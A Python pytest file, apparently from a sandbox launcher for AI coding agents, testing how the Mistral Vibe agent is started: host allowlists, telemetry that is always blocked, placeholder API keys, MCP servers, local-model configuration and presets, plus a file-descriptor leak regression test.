    assert plan["https_hosts"] == ["api.mistral.ai", "pypi.org"] and plan["vibe"]["enabled"] == [
        {"feature": "updates", "hosts": ["pypi.org"]}]
    run = pm.run("--vibe-enable", "updates")
    assert run.env["VIBE_ENABLE_UPDATE_CHECKS"] == "true" and run.env["VIBE_ENABLE_AUTO_UPDATE"] == "false"
    assert ("pypi.org", "/simple/mistral-vibe/**") not in vibe_denied_paths(run)
    assert pm.plan("-vx", "account")["https_hosts"][1:] == ["console.mistral.ai", "auth.mistral.ai", "chat.mistral.ai"]
    run = pm.run("--vibe-enable", "model-catalog,connectors")
    assert run.env["VIBE_ENABLE_MODEL_CATALOG"] == "true" and run.env["VIBE_ENABLE_CONNECTORS"] == "true"
    pm.refused("--vibe-enable", "telemetry", match="not a Mistral Vibe feature")
    pm.refused("--vibe-enable", "updates", "--offline", match="needs the network")
    pm.refused("--vibe-enable", "account", "--mode", "high", match="widens the security mode high")


@vibe_scenario
def vibe_refuses_what_it_cannot_do_here(pm):
    """Vibe updating itself, its own key setup, and rules for its own tools (no layer a start can install)."""
    rules = pm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    with pytest.raises(ValueError, match="cannot be enforced for Mistral Vibe"):
        pm.run("--rules", str(rules))
    for args, why in ((["update"], "read-only"), (["--check-upgrade"], "read-only"), (["--setup"], "--api-key")):
        with pytest.raises(ValueError, match=why):
            pm.run(agent_args=args)
    pm.run(agent_args=["--prompt=update the readme"])  # a word of the task is no subcommand
    pm.run(agent_args=["mcp", "add", "x"])
    assert pm.plan("--with", "codex")["companions"] == ["codex"]


@vibe_scenario
def vibe_telemetry_is_never_switchable(pm):
    """The user's rule: Mistral Vibe's telemetry is always off. With every feature on and --telemetry on the variables
    and the proxy's refusals of its hosts hold; what would hide them is refused."""
    every = ",".join(VIBE_MODULE.FEATURES)
    plan = pm.plan("--vibe-enable", every, "--telemetry", "on")
    assert plan["vibe"]["telemetry"]["switchable"] is False
    assert not set(VIBE_MODULE.rule_hosts()) & set(plan["https_hosts"])
    run = pm.run("--vibe-enable", every, "--telemetry", "on")
    for key, value in VIBE_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    rules = [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
             if rule["id"].startswith("telemetry-vibe-")]
    listed = lambda value: value if isinstance(value, list) else [value]  # noqa: E731
    assert {host for rule in rules for host in listed(rule["host"])} >= set(VIBE_MODULE.rule_hosts())
    assert all(rule["decision"] == "deny" for rule in rules)
    for host in ("experiments.mistral.services", "api.mistral.ai", "o4507101628137472.ingest.de.sentry.io"):
        pm.refused("--no-inspect", host, match="telemetry")
    pm.refused("--allow-host", "experiments.mistral.services", match="telemetry is always off")
    pm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@vibe_scenario
def vibe_gets_the_mcp_servers_as_a_variable(pm):
    run = pm.run("--mcp", "demo")
    servers = json.loads(run.env["VIBE_MCP_SERVERS"])
    assert [server["name"] for server in servers] == ["sandbox_ai_demo"] and servers[0]["transport"] == "stdio"
    assert servers[0]["args"] == s.mcp_bridge_args("demo") and "--mcp-config" not in run.config["command"]
    assert "VIBE_MCP_SERVERS" not in pm.run().env


@vibe_scenario
def vibe_model_effort_thinking_skip_permissions_and_api_keys(pm):
    """--model as one of its aliases, --effort as its --thinking, --show-thinking off as show_thinking_nodes, -D as
    --auto-approve, a Mistral key as a placeholder."""
    run = pm.run("--model", "mistral-medium-3.5", "--effort", "high", "--show-thinking", "off",
                 "--dangerously-skip-permissions")
    command = run.config["command"]
    assert command[0].endswith("vibe") and "--auto-approve" in command and "--yolo" not in command
    assert command[command.index("--model") + 1] == "mistral-medium-3.5"
    assert command[command.index("--thinking") + 1] == "high"
    assert run.env["VIBE_SHOW_THINKING_NODES"] == "false"
    assert "VIBE_SHOW_THINKING_NODES" not in pm.run().env
    pm.refused("--effort", "huge", match="--effort for vibe is one of")
    s.load_secret_store_module().main(["set", "MISTRAL_API_KEY", "--from-env", "GOOSE_FAKE_BOT"], out=lambda line: None)
    run = pm.run("--api-key", "api.mistral.ai=MISTRAL_API_KEY")
    assert run.env["MISTRAL_API_KEY"] != os.environ["GOOSE_FAKE_BOT"], "a placeholder, the key on the wire only"


@vibe_scenario
def vibe_with_a_local_model(pm):
    """--llm: a provider and the model as variables (OpenAI chat completions at the server's /v1 URL, the placeholder as
    key, the model's context window, only that model), no --model, the waits of a server of your own, no file written,
    the loop guard's text as a skill."""
    if pm.backend == "bwrap":
        llm_endpoint(pm, url="http://10.0.0.5:11434", contexts={"qwen3:8b": 32768})
    else:
        llm_endpoint(pm, url="http://127.0.0.1:11434", contexts={"qwen3:8b": 32768})
    plan = pm.plan("--llm", "gpu", "--llm-param", "loop_guard=on")
    assert plan["llm"]["config"].startswith("environment (VIBE_PROVIDERS") and plan["llm"]["api"] == "openai-chat"
    run = pm.run("--llm", "gpu", "--llm-param", "loop_guard=on")
    assert "--model" not in run.config["command"]
    [provider] = json.loads(run.env["VIBE_PROVIDERS"])
    assert provider["api_base"] == plan["llm"]["agent_url"] and provider["api_key_env_var"] == "SANDBOX_AI_LLM_KEY"
    assert provider["api_style"] == "openai" and provider["backend"] == "generic"
    assert run.env["SANDBOX_AI_LLM_KEY"] == PLACEHOLDER
    [model] = json.loads(run.env["VIBE_MODELS"])
    assert model["name"] == "qwen3:8b" and model["max_context_length"] == 32768 and model["provider"] == provider["name"]
    assert run.env["VIBE_ACTIVE_MODEL"] == model["alias"] and run.env["VIBE_ENABLE_BUILTIN_MODELS"] == "false"
    assert float(run.env["VIBE_API_STREAM_IDLE_TIMEOUT"]) >= 600, "a server of your own is waited for"
    assert not [name for name in run.home_files if name.startswith(".vibe/") and name != ".vibe/AGENTS.md"]
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.env) + json.dumps(run.managed)


@vibe_scenario
def vibe_has_no_login_of_its_own_to_copy(pm):
    """Its key comes with --api-key (the proxy puts it on the wire): nothing of the host's is copied in."""
    assert s.AUTH_TARGETS["vibe"] == ".vibe/.env" and "vibe" in s.NO_LOGIN_AGENTS
    assert pm.run().auth is None


@vibe_scenario
def vibe_presets_start(pm):
    """Mistral Vibe (default), Coding with Mistral Vibe (Mistral's API by its key, PyPI, npm, GitHub) and Mistral Vibe with
    a local model (only the server): a dry run and a whole start each."""
    s.load_secret_store_module().main(["set", "MISTRAL_API_KEY", "--from-env", "GOOSE_FAKE_BOT"], out=lambda line: None)
    assert pm.plan("--preset", "default-vibe")["https_hosts"] == ["api.mistral.ai"]
    plan = pm.plan("--preset", "coding-vibe")
    assert "api.mistral.ai" in plan["https_hosts"] and "pypi.org" in plan["https_hosts"]
    assert not set(VIBE_MODULE.rule_hosts()) & set(plan["https_hosts"])
    command = pm.run("--preset", "coding-vibe").config["command"]
    assert command[command.index("--model") + 1] == "mistral-large-4-0"
    if pm.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = pm.plan("--preset", "vibe-local-llm")
    assert plan["https_hosts"] == []
    run = pm.run("--preset", "vibe-local-llm")
    [provider] = json.loads(run.env["VIBE_PROVIDERS"])
    assert provider["api_base"] == "http://127.0.0.1:1234/v1"
    assert json.loads(run.env["VIBE_MODELS"])[0]["name"] == "qwen/qwen3-coder-30b"


@pytest.mark.parametrize("scenario", list(VIBE))
def test_vibe(scenario, vbm):
    VIBE[scenario](vbm)


test_network = table_test(NETWORK)
test_proxy = table_test(PROXY)
test_approvals = table_test(APPROVALS)
test_git = table_test(GIT)
test_kits = table_test(KITS)
test_state_dir_and_sessions = table_test(STATE)
test_every_start = table_test(STARTS)
test_devices = table_test(DEVICES)
test_limits = table_test(LIMITS)
test_display = table_test(DISPLAY)
test_logs = table_test(LOGS)
test_mcp = table_test(MCP)
test_policy = table_test(POLICY)
test_project_file = table_test(PROJECT)
test_sandbox_subnet = table_test(SUBNET)
test_workspaces_and_agent_options = table_test(AGENT)
test_llm_servers = table_test(LLM)
test_vpn = table_test(VPN)
test_presets = table_test(PRESETS_TABLE)


def test_a_launcher_holds_no_descriptor_of_a_run_it_ended(m):
    """Review 3 (robustness): every start took its run's supervisor.lock and never closed it - a launcher that goes
    on after a run (a team's, this suite's: ~950 descriptors) ran into select()'s limit of 1024. Once the run's
    directory is gone, its lock is let go of and its descriptor closed; repeated starts open none for good."""
    m.run()  # (the first start loads what is loaded once)
    before = len(os.listdir("/proc/self/fd"))
    for _ in range(3):
        m.run()
    assert len(os.listdir("/proc/self/fd")) <= before
